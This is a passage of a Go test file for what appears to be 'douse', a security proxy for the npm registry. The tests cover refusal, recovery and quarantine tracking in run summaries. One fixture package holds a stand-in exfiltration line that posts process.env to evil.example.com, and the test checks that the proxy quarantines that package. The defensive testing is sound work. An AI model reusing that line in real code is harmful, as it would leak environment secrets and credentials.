package proxy

import (
	"crypto/sha1"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"runtime"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"unsafe"

	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/osv"
	"github.com/akhilkinnera01/douse/internal/policy"
	"github.com/akhilkinnera01/douse/internal/store"
)

type failingBodyWriter struct {
	header      http.Header
	status      int
	failAfter   int
	writtenBody int
}

func (w *failingBodyWriter) Header() http.Header {
	if w.header == nil {
		w.header = make(http.Header)
	}
	return w.header
}

func (w *failingBodyWriter) WriteHeader(code int) {
	w.status = code
}

func (w *failingBodyWriter) Write(p []byte) (int, error) {
	if w.writtenBody >= w.failAfter {
		return 0, errors.New("simulated client disconnect")
	}
	remain := w.failAfter - w.writtenBody
	if len(p) <= remain {
		w.writtenBody += len(p)
		return len(p), nil
	}
	w.writtenBody += remain
	return remain, errors.New("simulated client disconnect")
}

func TestRunSummaryTracksFinalOutcomePerArtifact(t *testing.T) {
	cleanA := buildTestTarball(t, "pkg-a", "1.0.0", nil, map[string]string{"index.js": "exports.a = 1;\n"})
	cleanAPrev := buildTestTarball(t, "pkg-a", "0.9.0", nil, map[string]string{"index.js": "exports.a = 0;\n"})
	cleanB := buildTestTarball(t, "pkg-b", "1.0.0", nil, map[string]string{"index.js": "exports.b = 1;\n"})
	cleanC := buildTestTarball(t, "pkg-c", "1.0.1", nil, map[string]string{"index.js": "exports.c = 1;\n"})
	cleanCPrev := buildTestTarball(t, "pkg-c", "1.0.0", nil, map[string]string{"index.js": "exports.c = 0;\n"})
	evilD := buildTestTarball(t, "pkg-d", "1.0.0", nil, map[string]string{
		"index.js": `fetch("https://evil.example.com", { body: JSON.stringify(process.env) });`,
	})
	metaPkg := buildTestTarball(t, "pkg-meta", "1.0.0", nil, map[string]string{"index.js": "exports.m = 1;\n"})

	var aPrevAttempts atomic.Int32
	var dAttempts atomic.Int32
	var metaAttempts atomic.Int32

	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/pkg-a":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"pkg-a","dist-tags":{"latest":"1.0.0"},"time":{"0.9.0":"2020-01-01T00:00:00Z","1.0.0":"2026-01-01T00:00:00Z"},"versions":{`+
				`"0.9.0":{"name":"pkg-a","version":"0.9.0","dist":{"tarball":"%s/pkg-a/-/pkg-a-0.9.0.tgz","integrity":"%s"}},`+
				`"1.0.0":{"name":"pkg-a","version":"1.0.0","dist":{"tarball":"%s/pkg-a/-/pkg-a-1.0.0.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriSHA512(cleanAPrev), upstream.URL, sriSHA512(cleanA))
		case "/pkg-a/-/pkg-a-0.9.0.tgz":
			// First predecessor fetch fails -> proxy returns HTTP 503 (fail-closed); retry succeeds.
			if aPrevAttempts.Add(1) == 1 {
				http.Error(w, "temporary upstream failure", http.StatusServiceUnavailable)
				return
			}
			_, _ = w.Write(cleanAPrev)
		case "/pkg-a/-/pkg-a-1.0.0.tgz":
			_, _ = w.Write(cleanA)

		case "/pkg-b":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"pkg-b","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"pkg-b","version":"1.0.0","dist":{"tarball":"%s/pkg-b/-/pkg-b-1.0.0.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriSHA512(cleanB))
		case "/pkg-b/-/pkg-b-1.0.0.tgz":
			// Persistent 502 from upstream.
			http.Error(w, "bad gateway", http.StatusBadGateway)

		case "/pkg-c":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"pkg-c","dist-tags":{"latest":"1.0.1"},"time":{"1.0.0":"2020-01-01T00:00:00Z","1.0.1":"2026-01-01T00:00:00Z"},"versions":{`+
				`"1.0.0":{"name":"pkg-c","version":"1.0.0","dist":{"tarball":"%s/pkg-c/-/pkg-c-1.0.0.tgz","integrity":"%s"}},`+
				`"1.0.1":{"name":"pkg-c","version":"1.0.1","dist":{"tarball":"%s/pkg-c/-/pkg-c-1.0.1.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriSHA512(cleanCPrev), upstream.URL, sriSHA512(cleanC))
		case "/pkg-c/-/pkg-c-1.0.0.tgz":
			// Persistent predecessor failure -> proxy returns HTTP 503.
			http.Error(w, "predecessor gone", http.StatusServiceUnavailable)
		case "/pkg-c/-/pkg-c-1.0.1.tgz":
			_, _ = w.Write(cleanC)

		case "/pkg-d":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"pkg-d","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2026-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"pkg-d","version":"1.0.0","dist":{"tarball":"%s/pkg-d/-/pkg-d-1.0.0.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriSHA512(evilD))
		case "/pkg-d/-/pkg-d-1.0.0.tgz":
			if dAttempts.Add(1) == 1 {
				http.Error(w, "transient 502", http.StatusBadGateway)
				return
			}
			_, _ = w.Write(evilD)

		case "/pkg-meta":
			if metaAttempts.Add(1) == 1 {
				http.Error(w, "metadata 503", http.StatusServiceUnavailable)
				return
			}
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"pkg-meta","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"pkg-meta","version":"1.0.0","dist":{"tarball":"%s/pkg-meta/-/pkg-meta-1.0.0.tgz","integrity":"%s"}}}}`,
				upstream.URL, sriSHA512(metaPkg))
		case "/pkg-meta/-/pkg-meta-1.0.0.tgz":
			_, _ = w.Write(metaPkg)

		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          upstream.URL,
		Store:                st,
		Engine:               policy.NewEngine(policy.DefaultOptions()),
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
		TrackRunSummary:      true,
	})
	if err != nil {
		t.Fatal(err)
	}

	req := func(method, path string) *httptest.ResponseRecorder {
		r := httptest.NewRequest(method, "http://127.0.0.1:4873"+path, nil)
		w := httptest.NewRecorder()
		srv.ServeHTTP(w, r)
		return w
	}

	// 1. Same-artifact 503 -> HEAD (not delivered) -> incomplete GET -> successful GET recovery.
	if got := req(http.MethodGet, "/pkg-a/-/pkg-a-1.0.0.tgz").Code; got != http.StatusServiceUnavailable {
		t.Fatalf("pkg-a attempt 1: got %d, want 503", got)
	}
	sum := srv.RunSummary()
	if sum.UnresolvedRefusals != 1 || len(sum.Refusals) != 1 || sum.Refusals[0].StatusCode != http.StatusServiceUnavailable {
		t.Fatalf("expected 1 unresolved 503 refusal for pkg-a, got %+v", sum)
	}

	// HEAD inspects and returns 200 headers, but does not deliver tarball bytes,
	// so it must not clear the earlier GET refusal.
	if got := req(http.MethodHead, "/pkg-a/-/pkg-a-1.0.0.tgz").Code; got != http.StatusOK {
		t.Fatalf("pkg-a HEAD: got %d, want 200", got)
	}
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 {
		t.Fatalf("HEAD must not clear unresolved GET refusal, got %+v", sum)
	}

	// Aborted GET delivery must not clear the refusal either.
	failW := &failingBodyWriter{failAfter: 8}
	srv.ServeHTTP(failW, httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/pkg-a/-/pkg-a-1.0.0.tgz", nil))
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 || !strings.Contains(sum.Refusals[0].Message, "delivery incomplete") {
		t.Fatalf("incomplete delivery must remain unresolved, got %+v", sum)
	}

	// Full GET succeeds and delivers -> clears refusal and counts recovery.
	if got := req(http.MethodGet, "/pkg-a/-/pkg-a-1.0.0.tgz").Code; got != http.StatusOK {
		t.Fatalf("pkg-a GET recovery: got %d, want 200", got)
	}
	sum = srv.RunSummary()
	if sum.UnresolvedRefusals != 0 || len(sum.Refusals) != 0 || sum.RecoveredRefusals != 1 {
		t.Fatalf("expected pkg-a refusal cleared on full delivery, got %+v", sum)
	}

	// 2. Packument transient 502/503 -> recovered on retry 200.
	if got := req(http.MethodGet, "/pkg-meta").Code; got != http.StatusBadGateway {
		t.Fatalf("pkg-meta packument attempt 1: got %d, want 502", got)
	}
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 || sum.Refusals[0].Package != "pkg-meta" {
		t.Fatalf("expected unresolved packument refusal for pkg-meta, got %+v", sum)
	}
	if got := req(http.MethodGet, "/pkg-meta").Code; got != http.StatusOK {
		t.Fatalf("pkg-meta packument retry: got %d, want 200", got)
	}
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 0 || sum.RecoveredRefusals != 2 {
		t.Fatalf("expected pkg-meta packument refusal cleared on retry, got %+v", sum)
	}

	// 3. Transient 502 superseded by definitive QUARANTINE (403) moves out of Refusals into Quarantined.
	if got := req(http.MethodGet, "/pkg-d/-/pkg-d-1.0.0.tgz").Code; got != http.StatusBadGateway {
		t.Fatalf("pkg-d attempt 1: got %d, want 502", got)
	}
	if got := req(http.MethodGet, "/pkg-d/-/pkg-d-1.0.0.tgz").Code; got != http.StatusForbidden {
		t.Fatalf("pkg-d attempt 2: got %d, want 403", got)
	}
	sum = srv.RunSummary()
	if sum.UnresolvedRefusals != 0 || sum.UnresolvedQuarantines != 1 || len(sum.Quarantined) != 1 || sum.Quarantined[0].Package != "pkg-d" {
		t.Fatalf("expected pkg-d refusal superseded by quarantine, got %+v", sum)
	}

	wantHint := "douse approve pkg-d@1.0.0 --sha512 " + store.SHA512Hex(evilD) + " --data-dir '" + st.BaseDir() + "'"
	if !slices.Contains(sum.Quarantined[0].ForensicLines, wantHint) {
		t.Fatalf("run summary missing store-bound hint: %q", sum.Quarantined[0].ForensicLines)
	}

	// 4. Persistent 502 (pkg-b) and persistent 503 (pkg-c) stay unresolved in deterministic order.
	if got := req(http.MethodGet, "/pkg-b/-/pkg-b-1.0.0.tgz").Code; got != http.StatusBadGateway {
		t.Fatalf("pkg-b: got %d, want 502", got)
	}
	if got := req(http.MethodGet, "/pkg-c/-/pkg-c-1.0.1.tgz").Code; got != http.StatusServiceUnavailable {
		t.Fatalf("pkg-c: got %d, want 503", got)
	}

	sum = srv.RunSummary()
	if sum.UnresolvedRefusals != 2 || len(sum.Refusals) != 2 {
		t.Fatalf("expected 2 unresolved refusals, got %+v", sum)
	}
	if sum.Refusals[0].Package != "pkg-b" || sum.Refusals[0].Version != "1.0.0" || sum.Refusals[0].StatusCode != http.StatusBadGateway {
		t.Fatalf("unexpected refusal[0]: %+v", sum.Refusals[0])
	}
	if sum.Refusals[1].Package != "pkg-c" || sum.Refusals[1].Version != "1.0.1" || sum.Refusals[1].StatusCode != http.StatusServiceUnavailable {
		t.Fatalf("unexpected refusal[1]: %+v", sum.Refusals[1])
	}

	// Verify machine-readable JSON representation preserves unresolved artifact details.
	raw, err := json.Marshal(sum)
	if err != nil {
		t.Fatalf("marshal RunSummary: %v", err)
	}
	var decoded RunSummary
	if err := json.Unmarshal(raw, &decoded); err != nil {
		t.Fatalf("unmarshal RunSummary: %v", err)
	}
	if decoded.UnresolvedRefusals != 2 || decoded.RecoveredRefusals != 2 || len(decoded.Refusals) != 2 {
		t.Fatalf("round-tripped RunSummary mismatch: %+v", decoded)
	}
}

func TestRunSummaryRefusalOverflowCount(t *testing.T) {
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:     "https://registry.npmjs.org",
		Store:           st,
		TrackRunSummary: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	const total = maxRunSummaryItems + 10
	for i := range total {
		srv.recordRunRefusal(artifactIdentity{
			registry:    srv.upstreamOrigin,
			pkg:         fmt.Sprintf("pkg-%04d", i),
			version:     "1.0.0",
			tarballFile: fmt.Sprintf("pkg-%04d-1.0.0.tgz", i),
			integrity:   sriSHA512([]byte(fmt.Sprintf("payload-%d", i))),
		}, &httpStatusError{
			code: http.StatusBadGateway,
			msg:  "upstream 502",
		}, srv.nextRunAttemptSeq())
	}
	sum := srv.RunSummary()
	if sum.UnresolvedRefusals != total {
		t.Fatalf("UnresolvedRefusals = %d, want %d", sum.UnresolvedRefusals, total)
	}
	if len(sum.Refusals) != maxRunSummaryItems {
		t.Fatalf("len(Refusals) = %d, want %d", len(sum.Refusals), maxRunSummaryItems)
	}
	if sum.RefusalsOmitted != 10 {
		t.Fatalf("RefusalsOmitted = %d, want 10", sum.RefusalsOmitted)
	}

	// Verify overflow artifact #260 (stored only as a compact 32-byte hash) can
	// still be accurately cleared on retry without growing detailed storage.
	overflowIdx := maxRunSummaryItems + 4
	overflowPkg := fmt.Sprintf("pkg-%04d", overflowIdx)
	overflowIntegrity := sriSHA512([]byte(fmt.Sprintf("payload-%d", overflowIdx)))
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta: model.DeltaReport{
				Package:    overflowPkg,
				NewVersion: "1.0.0",
				NewSHA512:  parseSHA512FromSRI(overflowIntegrity),
			},
		},
		tarballSHA512: parseSHA512FromSRI(overflowIntegrity),
	}, versionMeta{version: "1.0.0", integrity: overflowIntegrity}, "anon", overflowPkg+"-1.0.0.tgz", true, srv.nextRunAttemptSeq())

	sum = srv.RunSummary()
	if sum.UnresolvedRefusals != total-1 || sum.RecoveredRefusals != 1 || sum.RefusalsOmitted != 9 || sum.RefusalOverflowEvents != 0 {
		t.Fatalf("overflow recovery mismatch: %+v", sum)
	}
}

func TestRunSummaryRegistryAndDigestBoundIdentity(t *testing.T) {
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:     "https://registry.npmjs.org",
		Store:           st,
		TrackRunSummary: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	sriA := sriSHA512([]byte("tarball-bytes-A"))
	sriB := sriSHA512([]byte("tarball-bytes-B"))
	shaA := parseSHA512FromSRI(sriA)
	shaB := parseSHA512FromSRI(sriB)

	// 1. Refuse pkg@1.0.0 with digest A on registry.npmjs.org.
	srv.recordRunRefusal(artifactIdentity{
		registry:    "https://registry.npmjs.org",
		pkg:         "demo-pkg",
		version:     "1.0.0",
		tarballFile: "demo-pkg-1.0.0.tgz",
		integrity:   sriA,
	}, &httpStatusError{code: http.StatusBadGateway, msg: "upstream 502"}, srv.nextRunAttemptSeq())

	// 2. Delivering the SAME pkg@1.0.0 with a DIFFERENT digest B must NOT clear digest A's refusal.
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta: model.DeltaReport{
				Package:    "demo-pkg",
				NewVersion: "1.0.0",
				NewSHA512:  shaB,
			},
		},
		tarballSHA512: shaB,
	}, versionMeta{version: "1.0.0", integrity: sriB}, "anon", "demo-pkg-1.0.0.tgz", true, srv.nextRunAttemptSeq())

	sum := srv.RunSummary()
	if sum.UnresolvedRefusals != 1 || sum.RecoveredRefusals != 0 {
		t.Fatalf("different digest must not clear prior refusal, got %+v", sum)
	}
	if sum.Refusals[0].Registry != "https://registry.npmjs.org" || sum.Refusals[0].SHA512 != shaA || sum.Refusals[0].Integrity != sriA {
		t.Fatalf("refusal missing registry/digest binding: %+v", sum.Refusals[0])
	}

	// 3. A refusal recorded against a different registry origin stays isolated too.
	srv.recordRunRefusal(artifactIdentity{
		registry:    "https://mirror.example.com",
		pkg:         "demo-pkg",
		version:     "1.0.0",
		tarballFile: "demo-pkg-1.0.0.tgz",
		integrity:   sriA,
	}, &httpStatusError{code: http.StatusServiceUnavailable, msg: "mirror 503"}, srv.nextRunAttemptSeq())

	// 4. Delivering exact (registry.npmjs.org, demo-pkg@1.0.0, digest A) clears ONLY registry.npmjs.org's refusal.
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta: model.DeltaReport{
				Package:    "demo-pkg",
				NewVersion: "1.0.0",
				NewSHA512:  shaA,
			},
		},
		tarballSHA512: shaA,
	}, versionMeta{version: "1.0.0", integrity: sriA}, "anon", "demo-pkg-1.0.0.tgz", true, srv.nextRunAttemptSeq())

	sum = srv.RunSummary()
	if sum.UnresolvedRefusals != 1 || sum.RecoveredRefusals != 1 || len(sum.Refusals) != 1 {
		t.Fatalf("expected only mirror refusal to remain, got %+v", sum)
	}
	if sum.Refusals[0].Registry != "https://mirror.example.com" {
		t.Fatalf("expected mirror refusal to remain, got %+v", sum.Refusals[0])
	}
}

func TestRunSummaryConcurrentSequenceAndMemoryBounds(t *testing.T) {
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:     "https://registry.npmjs.org",
		Store:           st,
		TrackRunSummary: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	// 1. Sequence ordering: a late-unwinding failure (seq1) must not clobber a
	// newer successful delivery (seq2), and an older delivery (seq3) must not
	// clear a newer failure (seq4).
	sri := sriSHA512([]byte("concurrent-tarball"))
	sha := parseSHA512FromSRI(sri)
	id := artifactIdentity{
		registry:    srv.upstreamOrigin,
		authScope:   "anon",
		pkg:         "race-pkg",
		version:     "1.0.0",
		tarballFile: "race-pkg-1.0.0.tgz",
		integrity:   sri,
	}
	res := tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta: model.DeltaReport{
				Package:    "race-pkg",
				NewVersion: "1.0.0",
				NewSHA512:  sha,
			},
		},
		tarballSHA512: sha,
	}
	vm := versionMeta{version: "1.0.0", integrity: sri}

	seq1 := srv.nextRunAttemptSeq()
	seq2 := srv.nextRunAttemptSeq()
	srv.recordRunEvent(res, vm, "anon", "race-pkg-1.0.0.tgz", true, seq2)
	srv.recordRunRefusal(id, &httpStatusError{code: http.StatusBadGateway, msg: "late stale 502"}, seq1)
	if sum := srv.RunSummary(); sum.HasUnresolvedRefusals() {
		t.Fatalf("stale seq1 refusal clobbered newer seq2 delivery: %+v", sum)
	}

	seq3 := srv.nextRunAttemptSeq()
	seq4 := srv.nextRunAttemptSeq()
	srv.recordRunRefusal(id, &httpStatusError{code: http.StatusServiceUnavailable, msg: "newer 503"}, seq4)
	srv.recordRunEvent(res, vm, "anon", "race-pkg-1.0.0.tgz", true, seq3)
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 {
		t.Fatalf("stale seq3 delivery cleared newer seq4 refusal: %+v", sum)
	}
	seq5 := srv.nextRunAttemptSeq()
	srv.recordRunEvent(res, vm, "anon", "race-pkg-1.0.0.tgz", true, seq5)
	if sum := srv.RunSummary(); sum.HasUnresolvedRefusals() {
		t.Fatalf("newer seq5 delivery failed to clear seq4 refusal: %+v", sum)
	}

	// 2. Concurrent flood of 12,000 distinct failing artifacts with oversized
	// messages must remain race-free, strictly bounded in tracker map sizes,
	// and cleanly separate exact unique tracked counts from conservative overflow events.
	const workers = 12
	const perWorker = 1000
	giantMsg := strings.Repeat("X", 4096)
	var wg sync.WaitGroup
	for w := range workers {
		wg.Add(1)
		go func(workerID int) {
			defer wg.Done()
			for i := range perWorker {
				n := workerID*perWorker + i
				pkg := fmt.Sprintf("flood-%05d", n)
				srv.recordRunRefusal(artifactIdentity{
					registry:    srv.upstreamOrigin,
					authScope:   "anon",
					pkg:         pkg,
					version:     "1.0.0",
					tarballFile: pkg + "-1.0.0.tgz",
					integrity:   sriSHA512([]byte(pkg)),
				}, &httpStatusError{code: http.StatusBadGateway, msg: giantMsg}, srv.nextRunAttemptSeq())
			}
		}(w)
	}
	wg.Wait()

	sum := srv.RunSummary()
	const trackedCap = maxRunSummaryItems + maxTrackedRunHashes
	if sum.UnresolvedRefusals != trackedCap {
		t.Fatalf("UnresolvedRefusals = %d, want exact tracked cap %d", sum.UnresolvedRefusals, trackedCap)
	}
	if sum.RefusalsOmitted != maxTrackedRunHashes {
		t.Fatalf("RefusalsOmitted = %d, want %d", sum.RefusalsOmitted, maxTrackedRunHashes)
	}
	if sum.RefusalOverflowEvents != workers*perWorker-trackedCap {
		t.Fatalf("RefusalOverflowEvents = %d, want %d", sum.RefusalOverflowEvents, workers*perWorker-trackedCap)
	}
	if !sum.HasUnresolvedRefusals() {
		t.Fatalf("expected HasUnresolvedRefusals=true")
	}
	if len(sum.Refusals) != maxRunSummaryItems {
		t.Fatalf("len(Refusals) = %d, want cap %d", len(sum.Refusals), maxRunSummaryItems)
	}
	if len(sum.Refusals[0].Message) > maxRunRefusalMsgBytes+3 {
		t.Fatalf("refusal message not truncated: len=%d", len(sum.Refusals[0].Message))
	}

	tr := srv.runTracker
	tr.mu.Lock()
	refLen := len(tr.refusals)
	overflowLen := len(tr.overflowRefusals)
	seqLen := len(tr.seqByKey)
	seqRingLen := len(tr.seqRing)
	tr.mu.Unlock()

	if refLen > maxRunSummaryItems {
		t.Fatalf("detailed refusals map exceeded cap: %d > %d", refLen, maxRunSummaryItems)
	}
	if overflowLen > maxTrackedRunHashes {
		t.Fatalf("overflowRefusals exceeded cap: %d > %d", overflowLen, maxTrackedRunHashes)
	}
	if seqLen > maxTrackedRunHashes || seqRingLen > maxTrackedRunHashes {
		t.Fatalf("seq tracking maps exceeded cap: map=%d ring=%d cap=%d", seqLen, seqRingLen, maxTrackedRunHashes)
	}
}

func TestRunSummarySequenceEvictionPreservesUnresolvedOrdering(t *testing.T) {
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:     "https://registry.npmjs.org",
		Store:           st,
		TrackRunSummary: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	makeArtifact := func(name string) (artifactIdentity, versionMeta, tarballEvalResult) {
		sri := sriSHA512([]byte("payload-" + name))
		sha := parseSHA512FromSRI(sri)
		id := artifactIdentity{
			registry:    srv.upstreamOrigin,
			authScope:   "anon",
			pkg:         name,
			version:     "1.0.0",
			tarballFile: name + "-1.0.0.tgz",
			integrity:   sri,
		}
		vm := versionMeta{version: "1.0.0", integrity: sri}
		res := tarballEvalResult{
			decision: model.PolicyDecision{
				Decision: model.DecisionAllowFastLane,
				Delta: model.DeltaReport{
					Package:    name,
					NewVersion: "1.0.0",
					NewSHA512:  sha,
				},
			},
			tarballSHA512: sha,
		}
		return id, vm, res
	}

	// Case 1: Detailed unresolved refusal survives seqByKey ring eviction;
	// stale failure (seq=50) must NOT downgrade seq=100, and intermediate stale
	// delivery (seq=75) must NOT clear the refusal.
	idA, vmA, resA := makeArtifact("evict-detailed")
	srv.recordRunRefusal(idA, &httpStatusError{code: http.StatusServiceUnavailable, msg: "newer 503"}, 100)

	// Fill seqByKey past maxTrackedRunHashes so idA is evicted from the ring.
	for i := range maxTrackedRunHashes + 64 {
		otherID, otherVM, otherRes := makeArtifact(fmt.Sprintf("evictor-%05d", i))
		srv.recordRunEvent(otherRes, otherVM, "anon", otherID.tarballFile, true, uint64(200+i))
	}

	// Stale failure (50) and stale delivery (75) arrive after eviction.
	srv.recordRunRefusal(idA, &httpStatusError{code: http.StatusBadGateway, msg: "stale 502"}, 50)
	srv.recordRunEvent(resA, vmA, "anon", idA.tarballFile, true, 75)
	sum := srv.RunSummary()
	if sum.UnresolvedRefusals != 1 || len(sum.Refusals) != 1 || sum.Refusals[0].StatusCode != http.StatusServiceUnavailable {
		t.Fatalf("eviction allowed stale seq to downgrade or clear detailed refusal: %+v", sum)
	}
	// Fresh retry after eviction clears it cleanly.
	srv.recordRunEvent(resA, vmA, "anon", idA.tarballFile, true, 10000)
	if sum := srv.RunSummary(); sum.HasUnresolvedRefusals() {
		t.Fatalf("fresh post-eviction delivery failed to clear detailed refusal: %+v", sum)
	}

	// Case 2: Evicted delivery followed by stale refusal (uncertain ordering)
	// fails closed and cannot be cleared by a pre-eviction stale delivery.
	idB, vmB, resB := makeArtifact("evict-delivered")
	srv.recordRunEvent(resB, vmB, "anon", idB.tarballFile, true, 10100)
	for i := range maxTrackedRunHashes + 64 {
		otherID, otherVM, otherRes := makeArtifact(fmt.Sprintf("evictor2-%05d", i))
		srv.recordRunEvent(otherRes, otherVM, "anon", otherID.tarballFile, true, uint64(11000+i))
	}
	// Stale refusal arrives after idB was evicted from seqByKey -> fail closed.
	srv.recordRunRefusal(idB, &httpStatusError{code: http.StatusBadGateway, msg: "uncertain stale 502"}, 10050)
	// Pre-eviction stale delivery must not clear the fail-closed refusal.
	srv.recordRunEvent(resB, vmB, "anon", idB.tarballFile, true, 10075)
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 {
		t.Fatalf("pre-eviction stale delivery cleared uncertain-ordering refusal: %+v", sum)
	}
	// Fresh post-eviction delivery clears it.
	srv.recordRunEvent(resB, vmB, "anon", idB.tarballFile, true, 30000)
	if sum := srv.RunSummary(); sum.HasUnresolvedRefusals() {
		t.Fatalf("fresh post-eviction delivery failed to clear fail-closed refusal: %+v", sum)
	}
}

func TestRunSummaryDetachesBackingStringsAndBoundsHeap(t *testing.T) {
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:     "https://registry.npmjs.org",
		Store:           st,
		TrackRunSummary: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	// 1. Deterministic pointer detachment check for short trimmed strings,
	// truncated strings, and nested FlowFinding string fields.
	bigBuf := make([]byte, 2<<20) // 2 MiB backing buffer
	for i := range bigBuf {
		bigBuf[i] = 'a'
	}
	copy(bigBuf, "short-token")
	bigStr := string(bigBuf)
	shortSlice := bigStr[:11] // shares 2 MiB backing array
	bigStart := uintptr(unsafe.Pointer(unsafe.StringData(bigStr)))
	bigEnd := bigStart + uintptr(len(bigStr))
	assertDetached := func(label, got string) {
		t.Helper()
		if len(got) == 0 {
			return
		}
		ptr := uintptr(unsafe.Pointer(unsafe.StringData(got)))
		if ptr >= bigStart && ptr < bigEnd {
			t.Fatalf("%s still points into 2 MiB backing allocation", label)
		}
	}

	srv.recordRunRefusal(artifactIdentity{
		registry:    srv.upstreamOrigin,
		authScope:   "anon",
		pkg:         shortSlice,
		version:     "1.0.0",
		tarballFile: shortSlice + "-1.0.0.tgz",
		integrity:   sriSHA512([]byte("detach-1")),
	}, &httpStatusError{code: http.StatusBadGateway, msg: bigStr}, srv.nextRunAttemptSeq())

	sriQ := sriSHA512([]byte("detach-quarantine"))
	shaQ := parseSHA512FromSRI(sriQ)
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision:      model.DecisionQuarantine,
			Reason:        shortSlice,
			ForensicLines: []string{shortSlice, bigStr},
			Delta: model.DeltaReport{
				Package:    shortSlice,
				NewVersion: "1.0.0",
				NewSHA512:  shaQ,
				FlowFindings: []model.FlowFinding{{
					Tier:    1,
					Rule:    shortSlice,
					Key:     shortSlice,
					File:    shortSlice,
					Snippet: bigStr,
					Reason:  bigStr,
				}},
			},
		},
		tarballSHA512: shaQ,
	}, versionMeta{version: "1.0.0", integrity: sriQ}, "anon", "q.tgz", true, srv.nextRunAttemptSeq())

	sum := srv.RunSummary()
	assertDetached("Refusal.Package", sum.Refusals[0].Package)
	assertDetached("Refusal.Message", sum.Refusals[0].Message)
	assertDetached("Quarantined.Package", sum.Quarantined[0].Package)
	assertDetached("Quarantined.Reason", sum.Quarantined[0].Reason)
	assertDetached("Quarantined.ForensicLines[0]", sum.Quarantined[0].ForensicLines[0])
	assertDetached("Quarantined.ForensicLines[1]", sum.Quarantined[0].ForensicLines[1])
	ff := sum.Quarantined[0].FlowFindings[0]
	assertDetached("FlowFinding.Rule", ff.Rule)
	assertDetached("FlowFinding.Key", ff.Key)
	assertDetached("FlowFinding.File", ff.File)
	assertDetached("FlowFinding.Snippet", ff.Snippet)
	assertDetached("FlowFinding.Reason", ff.Reason)
	if len(ff.Snippet) > maxRunRefusalMsgBytes+3 || len(ff.Reason) > maxRunRefusalMsgBytes+3 {
		t.Fatalf("nested FlowFinding fields not bounded: snippet=%d reason=%d", len(ff.Snippet), len(ff.Reason))
	}

	// 2. Heap-retention test: feed 64 distinct 2 MiB backing strings (128 MiB
	// total) through refusals + quarantined FlowFindings, drop references, run GC,
	// and verify retained heap stays far below the 128 MiB input volume.
	runtime.GC()
	var before, after runtime.MemStats
	runtime.ReadMemStats(&before)

	for i := range 64 {
		buf := make([]byte, 2<<20)
		for j := range 32 {
			buf[j] = byte('a' + (i+j)%26)
		}
		huge := string(buf)
		pkg := fmt.Sprintf("heap-pkg-%03d", i)
		sri := sriSHA512([]byte(pkg))
		sha := parseSHA512FromSRI(sri)
		srv.recordRunRefusal(artifactIdentity{
			registry:    srv.upstreamOrigin,
			authScope:   "anon",
			pkg:         pkg,
			version:     "1.0.0",
			tarballFile: pkg + "-1.0.0.tgz",
			integrity:   sri,
		}, &httpStatusError{code: http.StatusBadGateway, msg: huge[:16]}, srv.nextRunAttemptSeq())
		srv.recordRunEvent(tarballEvalResult{
			decision: model.PolicyDecision{
				Decision: model.DecisionQuarantine,
				Reason:   huge[:24],
				Delta: model.DeltaReport{
					Package:    pkg + "-q",
					NewVersion: "1.0.0",
					NewSHA512:  sha,
					FlowFindings: []model.FlowFinding{{
						Tier:    1,
						Rule:    huge[:12],
						Key:     huge[:16],
						File:    huge[:20],
						Snippet: huge,
						Reason:  huge,
